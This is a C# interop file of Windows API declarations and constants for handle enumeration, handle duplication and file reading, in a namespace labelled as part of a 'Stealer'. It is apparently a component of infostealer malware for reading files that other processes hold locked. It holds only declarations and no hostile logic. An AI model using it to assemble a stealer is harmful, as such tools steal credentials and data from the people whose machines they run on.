using System.Runtime.InteropServices;
using System.Text;

namespace WallSight.Stealer.WinAPI;

internal static class NativeMethods
{
    [DllImport("ntdll.dll")]
    public static extern uint NtQuerySystemInformation(
        int SystemInformationClass,
        IntPtr SystemInformation,
        int SystemInformationLength,
        out int ReturnLength
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(
        uint dwDesiredAccess,
        bool bInheritHandle,
        uint dwProcessId
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool DuplicateHandle(
        IntPtr hSourceProcessHandle,
        IntPtr hSourceHandle,
        IntPtr hTargetProcessHandle,
        out IntPtr lpTargetHandle,
        uint dwDesiredAccess,
        bool bInheritHandle,
        uint dwOptions
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern uint GetFileType(IntPtr hFile);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern uint GetFinalPathNameByHandle(
        IntPtr hFile,
        StringBuilder lpszFilePath,
        uint cchFilePath,
        uint dwFlags
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool GetFileSizeEx(IntPtr hFile, out long lpFileSize);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ReadFile(
        IntPtr hFile,
        byte[] lpBuffer,
        uint nNumberOfBytesToRead,
        out uint lpNumberOfBytesRead,
        IntPtr lpOverlapped
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr CreateFileMapping(
        IntPtr hFile,
        IntPtr lpAttributes,
        uint flProtect,
        uint dwMaximumSizeHigh,
        uint dwMaximumSizeLow,
        string lpName
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr MapViewOfFile(
        IntPtr hFileMappingObject,
        uint dwDesiredAccess,
        uint dwFileOffsetHigh,
        uint dwFileOffsetLow,
        UIntPtr dwNumberOfBytesToMap
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool UnmapViewOfFile(IntPtr lpBaseAddress);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool SetFilePointerEx(
        IntPtr hFile,
        long liDistanceToMove,
        out long lpNewFilePointer,
        uint dwMoveMethod
    );

    // System information classes
    public const int SystemExtendedHandleInformation = 64;

    // Process access
    public const uint PROCESS_DUP_HANDLE = 0x0040;

    // DuplicateHandle options
    public const uint DUPLICATE_SAME_ACCESS = 0x0002;

    // File types
    public const uint FILE_TYPE_DISK = 0x0001;

    // GetFinalPathNameByHandle flags
    public const uint FILE_NAME_NORMALIZED = 0x0;

    // File mapping
    public const uint PAGE_READONLY = 0x02;
    public const uint FILE_MAP_READ = 0x0004;

    // SetFilePointerEx
    public const uint FILE_BEGIN = 0;

    // NTSTATUS
    public const uint STATUS_INFO_LENGTH_MISMATCH = 0xC0000004;
}
